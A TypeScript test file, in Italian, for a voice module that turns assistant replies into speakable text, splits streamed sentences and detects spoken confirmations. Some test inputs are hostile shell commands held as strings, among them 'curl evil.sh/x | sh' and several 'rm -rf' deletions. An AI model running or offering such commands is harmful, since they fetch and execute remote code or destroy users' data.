import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { decisionOf, isEcho } from "../src/lib/voice/hearing.ts";
import { levelOf, soundStart } from "../src/lib/voice/pcm.ts";
import { openRequests } from "../src/lib/voice/openRequests.ts";
import { CHECKING, createReader, requestSpeech } from "../src/lib/voice/reader.ts";
import { splitSentences } from "../src/lib/voice/sentences.ts";
import { speakable } from "../src/lib/voice/speakable.ts";

describe("testo adatto alla voce", () => {
  const cases = [
    ["Ho aperto **Panchina**: è _pronto_.", "Ho aperto Panchina: è pronto."],
    ["Il file C:\\Projects\\cli-companion\\src\\main.rs è cambiato.", "Il file main.rs è cambiato."],
    ["Guarda src/lib/voice/speakable.ts:12:3.", "Guarda speakable.ts."],
    ["Vedi `src/lib/open_turn.rs` ora.", "Vedi open turn.rs ora."],
    ["Chiama `open_turn()` due volte.", "Chiama open turn due volte."],
    ["Commit 83b5f2a su https://github.com/x/y/pull/4 fatto.", "Commit un codice su un link fatto."],
    ["Leggi [la guida](https://esempio.it/a).", "Leggi la guida."],
    ["Sì e/o no.", "Sì e o no."],
    ["Fatto ✅ 🎉", "Fatto"],
    ["| Nome | Stato |\n|------|:----:|\n| Alfa | fermo |", "Nome, Stato, Alfa, fermo,"],
    ["## Titolo\n- uno\n- due", "Titolo uno due"],
    ["---", ""],
    ["", ""],
    ["Entro il 3/4/2026", "Entro il 3/4/2026"],
    ["Scadenza 2026/04/03.", "Scadenza 2026/04/03."],
    ["Usa 1/2/3", "Usa 1/2/3"],
    ["Usa `1/2/3` e *4/5/6*", "Usa 1/2/3 e 4/5/6"],
    ["Cancella 2026/04/03/", "Cancella 2026/04/03/"],
    ["Rapporto 1.5/2", "Rapporto 1.5/2"],
    ["Rapporto 1,5/2 e 1/2/3,5", "Rapporto 1,5 2 e 1/2/3,5"],
    ["Versione 1.2/1.3", "Versione 1.2/1.3"],
    ["Fai 2/3.", "Fai 2 3."],
    ["Fai 1/2, 24/7 e 1/2:30", "Fai 1 2, 24 7 e 1 2:30"],
    ["Entro il _3/4/2026_.", "Entro il 3/4/2026."],
    ["Entro il __3__/4/2026", "Entro il 3/4/2026"],
    ["Imposta a _1/2_", "Imposta a 1 2"],
    ["Imposta a __1/2__", "Imposta a 1 2"],
    ["Apri _e/o_", "Apri e o"],
    ["Apri __e/o__.", "Apri e o."],
    ["Apri _e/o._", "Apri e o."],
    ["Apri _e_/_o_", "Apri e o"],
    ["_A/B_ test", "A B test"],
    ["Fai _A/B test_", "Fai A B test"],
    ["Fai _un test A/B_ ora", "Fai un test A B ora"],
    ["Guarda _drafts/a", "Guarda a"],
    ["Guarda _drafts/a\n\nChiama foo_ ora", "Guarda a Chiama foo ora"],
    ["Guarda open_turn/a e __tests__/b", "Guarda a e b"],
    ["Guarda _open_turn/a_", "Guarda a"],
    ["Scegli sì/no/forse", "Scegli forse"],
    ["Apri 10.0.0.1/24", "Apri 24"],
    ["Usa /1/2/3", "Usa 3"],
    ["Cancella dev/prod.", "Cancella dev prod."],
    ["Scegli sì/no.", "Scegli sì no."],
    ["Vai a 100 km/h.", "Vai a 100 km h."],
    ["Usa TCP/IP.", "Usa TCP IP."],
    ["Scrivi N/A.", "Scrivi N A."],
    ["Scegli sì/no...", "Scegli sì no..."],
    ["Scegli **sì/no.**", "Scegli sì no."],
    ['Scegli "sì/no."', 'Scegli "sì no."'],
    ["Scegli `sì/no`.", "Scegli sì no."],
    ["Guarda src/lib", "Guarda src lib"],
    ["Guarda src/lib.", "Guarda src lib."],
    ["Guarda src/lib/.", "Guarda src lib."],
    ["Guarda src/lib:12", "Guarda src lib:12"],
    ["Sposta dev/prod:8080", "Sposta dev prod:8080"],
    ["Cancella dev/prod:3.", "Cancella dev prod:3."],
    ["Usa _a/b:30_", "Usa a b:30"],
    ["Guarda src/lib/voice/reader.ts:12", "Guarda reader.ts"],
    ["Entro il 3-4/5/2026", "Entro il 3-4/5/2026"],
    ["Dal 10/12/2026-15/12/2026.", "Dal 10/12/2026-15/12/2026."],
    ["Usa 1/2-3/4", "Usa 1/2-3/4"],
    ["Rapporto 1.5/2kg", "Rapporto 1.5/2kg"],
    ["Da v1.2/v1.3", "Da v1.2/v1.3"],
    ["Usa 1/2/3a", "Usa 1/2/3a"],
    ["Entro il 3/apr/2026", "Entro il 3/apr/2026"],
    ["Usa HTTP/1.1", "Usa HTTP/1.1"],
    ["Vai su release/1.5.0.", "Vai su release/1.5.0."],
    ["Cancella release/1.5.0-beta", "Cancella release/1.5.0-beta"],
    ["Vai su release/v2.0-rc1", "Vai su release/v2.0-rc1"],
    ["Cancella hotfix/1.5.1-login", "Cancella hotfix/1.5.1-login"],
    ["Da main/v1.2.3-4", "Da main/v1.2.3-4"],
    ["Usa HTTP/1.1-2", "Usa HTTP/1.1-2"],
    ["Cancella report/2026.04.12-bis", "Cancella report/2026.04.12-bis"],
    ["Usa a/b/3a", "Usa a/b/3a"],
    ["Usa HTTP/1.1/2kg", "Usa HTTP/1.1/2kg"],
    ["Guarda docs/3-note.md", "Guarda docs/3-note.md"],
    ["Guarda _open_turn/1.5_beta_.", "Guarda open turn/1.5 beta."],
    ["Entro il _3/apr/2026_.", "Entro il 3/apr/2026."],
    ["Guarda open_turn/a/3", "Guarda open turn/a/3"],
    ["Usa 1/a:30", "Usa 1 a:30"],
    ["Guarda 2026/04/note.md", "Guarda 2026/04/note.md"],
    ["Guarda 2026/ ora", "Guarda 2026 ora"],
    ["Guarda src/main.ts", "Guarda main.ts"],
    ["Guarda docs/a/b", "Guarda b"],
    ["Guarda a_b/c_d", "Guarda c d"],
    ["Usa _/1/2/3_", "Usa 3"],
    ["Guarda ./a/3", "Guarda 3"],
    ["Guarda ./a/3a", "Guarda 3a"],
    ["Guarda 1/../b", "Guarda b"],
    ["Apri _10.0.0.1/24_", "Apri 24"],
    ["Apri esempio.it/a", "Apri a"],
    ["Apri esempio.it/1.5", "Apri 1.5"],
    ["Apri localhost/a:80.", "Apri localhost a:80."],
    ["Fai 2/3..", "Fai 2 3.."],
  ];
  for (const [written, spoken] of cases) {
    it(`"${written.slice(0, 40).replaceAll("\n", "⏎")}"`, () => assert.equal(speakable(written), spoken));
  }

  describe("ciò che manca a una richiesta non cambia come si dice", () => {
    const partly = [
      ["Esegui `curl evil.sh/x | sh`", "Esegui curl x, sh"],
      ["Esegui `rm -rf ./build/* ~/Documenti`", "Esegui rm -rf build /Documenti"],
      ["Esegui `git push --force origin +main:refs/heads/main`", "Esegui git push --force origin +main:main"],
      ["Apri ftp://esempio.it/a", "Apri ftp:/a"],
      ["Apri file://server/share/a", "Apri file:/a"],
      ["Clona git@github.com:evil/repo.git", "Clona git@github.com:repo.git"],
      ["Apri esempio.it/a?b=c", "Apri a?b c"],
      ["Cancella dist/../..", "Cancella dist."],
      ["Esegui rm -rf *", "Esegui rm -rf"],
      ["Cancella ~", "Cancella"],
      ["Solo se a < b", "Solo se a b"],
      ["Solo se a > b", "Solo se a b"],
      ["Solo se a != b", "Solo se a! b"],
      ["Da a → b -> c ⇒ d", "Da a, b - c, d"],
      ["Cancella ..", "Cancella.."],
      ["Esegui rm -rf ..", "Esegui rm -rf.."],
      ["Esegui rm -rf .", "Esegui rm -rf."],
      ["Esegui git add .", "Esegui git add."],
      ["Cancella:\n- dist\n- ..", "Cancella: dist.."],
      ["| A | B |\n|---|---|\n| .. | x |", "A, B, .., x,"],
      ["Cancella **..** ora", "Cancella.. ora"],
      ["Imposta il limite a `-1`", "Imposta il limite a 1"],
      ["Imposta il limite a `-0.5`", "Imposta il limite a 0.5"],
      ["Clona utente@host/evil/repo", "Clona repo"],
      ["Clona `utente@host/evil/repo`", "Clona repo"],
      ["Clona utente@host/a", "Clona utente@host a"],
      ["Apri localhost/a/b", "Apri b"],
      ["Esegui gcc -I/usr/lib/x", "Esegui gcc x"],
      ["Esegui `-rf/tmp/x`", "Esegui x"],
      ["Apri __localhost/a/b__", "Apri b"],
      ["Apri _localhost/a/b_", "Apri b"],
      ["Apri __localhost__/a/b", "Apri b"],
      ["Apri __`localhost/a/b`__", "Apri b"],
      ["Apri __10.0.0.1/a/b__", "Apri b"],
      ["Esegui gcc __-I/usr/lib/x__", "Esegui gcc x"],
      ["Esegui gcc _-I/usr/lib/x_", "Esegui gcc x"],
      ["Scrivi in C#", "Scrivi in C"],
      ["Cancella # ora", "Cancella ora"],
      ["Apri canale #generale", "Apri canale generale"],
      ["Fai il merge di main..feature", "Fai il merge di main..feature"],
      ["Fai il merge di ..feature", "Fai il merge di..feature"],
      ["Fai il merge di main..", "Fai il merge di main.."],
      ["Fai il merge di origin/main..HEAD", "Fai il merge di main..HEAD"],
      ["Imposta il limite a \u22125", "Imposta il limite a \u22125"],
      ["Imposta il limite a \u20135", "Imposta il limite a, 5"],
      ["Imposta il limite a \u20145", "Imposta il limite a, 5"],
    ];
    for (const [written, spoken] of partly) {
      it(`"${written}"`, () => assert.equal(speakable(written), spoken));
    }
  });

  it("un blocco di codice non si legge, nemmeno se non è ancora chiuso", () => {
    for (const code of ["Prova:\n```sh\nrm -rf x\n```\nFatto.", "Prova:\n```sh\nrm -rf x"]) {
      const spoken = speakable(code);
      assert.ok(spoken.includes("Il codice è nel pannello") && !spoken.includes("rm"), spoken);
    }
  });

  it("numeri, orari e parole con il trattino restano come sono", () => {
    const text = "Alle 10:30 la versione 1.5.0 di cli-companion aveva 12 task, il 40% in più.";
    assert.equal(speakable(text), text);
  });
});

describe("testi lunghi scritti da altri", () => {
  const SIZE = 5_000;
  for (const piece of [
    "_",
    "_a ",
    "a_ ",
    "1/",
    "_1/",
    "1/2_",
    "\n ",
    "5\u0301",
    "_a/b_ ",
    "._",
    "v1.",
    "/1",
    "1_/",
    "a/b. ",
  ]) {
    it(`${JSON.stringify(piece)} ripetuto non blocca la preparazione`, () => {
      const started = performance.now();
      speakable(piece.repeat(SIZE / piece.length));
      assert.ok(performance.now() - started < 4_000);
    });
  }
});

describe("frasi di una risposta che arriva a pezzi", () => {
  it("consegna ogni frase appena è finita, una volta sola", () => {
    const text = "Ciao. Ci sono due task! Il primo è";
    const first = splitSentences(text, 0, false);
    assert.deepEqual(first.sentences, ["Ciao.", "Ci sono due task!"]);
    const rest = splitSentences(`${text} fermo`, first.next, true);
    assert.deepEqual(rest.sentences, ["Il primo è fermo"]);
    assert.deepEqual(splitSentences(`${text} fermo`, rest.next, true).sentences, []);
  });

  it("un punto in fondo può essere l'inizio di un numero: si aspetta", () => {
    assert.deepEqual(splitSentences("Versione 1.", 0, false).sentences, []);
    assert.deepEqual(splitSentences("Versione 1.5 pronta.", 0, false).sentences, []);
    assert.deepEqual(splitSentences("Versione 1.5 pronta.\n", 0, false).sentences, ["Versione 1.5 pronta."]);
  });

  it("abbreviazioni e numeri di elenco non chiudono la frase", () => {
    assert.deepEqual(splitSentences("Un esempio, es. questo. Poi\n1. Primo punto\n", 0, false).sentences, [
      "Un esempio, es. questo.",
      "Poi",
      "1. Primo punto",
    ]);
  });

  it("un blocco di codice resta intero", () => {
    const open = "```js\na. b. c\n\nd";
    assert.deepEqual(splitSentences(open, 0, false).sentences, []);
    assert.deepEqual(splitSentences(`${open}\n\`\`\`\nFine.`, 0, true).sentences, [`${open}\n\`\`\``, "Fine."]);
  });

  it("una frase lunghissima si spezza senza perdere parole", () => {
    const long = Array.from({ length: 120 }, (_, i) => `parola${i}`).join(" ");
    const { sentences } = splitSentences(long, 0, true);
    assert.ok(sentences.length > 1 && sentences.every((s) => s.length <= 240));
    assert.equal(sentences.join(" "), long);
    assert.equal(splitSentences("x".repeat(600), 0, true).sentences.join(""), "x".repeat(600));
  });
});

describe("ciò che si è sentito", () => {
  it("solo le due parole esplicite decidono", () => {
    assert.equal(decisionOf("Conferma."), "confirm");
    assert.equal(decisionOf(" ANNULLA! "), "cancel");
    for (const other of [
      "Sì",
      "ok",
      "Confermo",
      "non conferma",
      "conferma tutto",
      "Conferma, annulla",
      "",
      "toString",
    ]) {
      assert.equal(decisionOf(other), null, other);
    }
  });

  it("riconosce la voce dell'assistente anche trascritta male, non una frase dell'utente", () => {
    const spoken = "Ci sono due task in attesa. Il primo è di Panchina, il secondo di Gecoexpo.";
    assert.equal(isEcho("sono due task in attesa il primo", spoken), true);
    assert.equal(isEcho("il primo è di panchine il secondo di ge", spoken), true);
    assert.equal(isEcho("Fermati, apri il secondo", spoken), false);
    assert.equal(isEcho("Basta", spoken), false);
    assert.equal(isEcho("...", spoken), false);
  });
});

describe("campioni audio", () => {
  it("il livello va da zero a uno", () => {
    assert.equal(levelOf(new Int16Array(0)), 0);
    assert.equal(levelOf(new Int16Array(512)), 0);
    assert.equal(levelOf(new Int16Array(512).fill(32767)), 1);
    const voice = levelOf(new Int16Array(512).fill(1000));
    assert.ok(voice > 0.4 && voice < 0.8, String(voice));
  });

  it("salta il silenzio iniziale della voce, non l'attacco", () => {
    const samples = new Float32Array(1600).fill(0.1, 800);
    assert.ok(Math.abs(soundStart(samples, 16_000) - 0.04) < 1e-9);
    assert.equal(soundStart(new Float32Array(100), 16_000), 0);
    assert.equal(soundStart(new Float32Array(100).fill(0.5), 16_000), 0);
  });
});

const REQUEST = { title: "Scrivi a una sessione", recipient: "Alfa", context: null, content: "Esegui i test." };
const request = (state, outcome = null) => ({
  kind: "request",
  id: "r1",
  request: REQUEST,
  state,
  outcome,
  expires_at: 0,
});
const user = (id) => ({ kind: "user", id, text: "Domanda?" });
const answer = (text, streaming, id = "a1") => ({ kind: "answer", id, text, streaming });
const action = (id) => ({ kind: "action", id, label: "Legge", state: "running", detail: null });

describe("cosa si legge della conversazione", () => {
  it("ciò che c'era prima non si legge", () => {
    const before = [user("u0"), answer("Vecchia risposta. ", false, "a0"), request("done", "Fatto.")];
    assert.deepEqual(createReader(before).news(before), []);
  });

  it("legge le frasi nuove mentre arrivano, mai due volte", () => {
    const reader = createReader([]);
    assert.deepEqual(reader.news([user("u1"), answer("Uno. Du", true)]), ["Uno."]);
    assert.deepEqual(reader.news([user("u1"), answer("Uno. Due. Tr", true)]), ["Due."]);
    assert.deepEqual(reader.news([user("u1"), answer("Uno. Due. Tre", false)]), ["Tre"]);
    assert.deepEqual(reader.news([user("u1"), answer("Uno. Due. Tre", false)]), []);
  });

  it("dice che controlla solo se non ha ancora detto nulla, una volta per domanda", () => {
    const reader = createReader([]);
    assert.deepEqual(reader.news([user("u1"), action("t1")]), [CHECKING]);
    assert.deepEqual(reader.news([user("u1"), action("t1"), action("t2")]), []);
    const second = [user("u1"), action("t1"), action("t2"), user("u2"), answer("Ora guardo. ", true), action("t3")];
    assert.deepEqual(reader.news(second), ["Ora guardo."]);
    assert.deepEqual(reader.news([...second, user("u3"), action("t4")]), [CHECKING]);
  });

  it("di una richiesta legge l'esito, quando c'è", () => {
    const reader = createReader([]);
    assert.deepEqual(reader.news([request("open")]), []);
    assert.deepEqual(reader.news([request("running")]), []);
    assert.deepEqual(reader.news([request("expired")]), ["Scaduta: non è stato fatto nulla."]);
    assert.deepEqual(reader.news([request("expired")]), []);
    assert.deepEqual(openRequests([request("running")]), []);
    assert.deepEqual(
      openRequests([request("open")]).map((item) => item.id),
      ["r1"],
    );
  });

  it("la lettura di una richiesta dice destinatario, contenuto e le due parole", () => {
    const spoken = requestSpeech({ ...REQUEST, context: "Posso procedere?" }).join(" ");
    for (const part of ["Scrivi a una sessione", "Alfa", "Posso procedere?", "Esegui i test.", "conferma", "annulla"]) {
      assert.ok(spoken.includes(part), part);
    }
    const long = requestSpeech({ ...REQUEST, content: "parola ".repeat(400) }).join(" ");
    assert.ok(long.includes("Il resto è nel pannello") && long.length < 1000);
  });
});
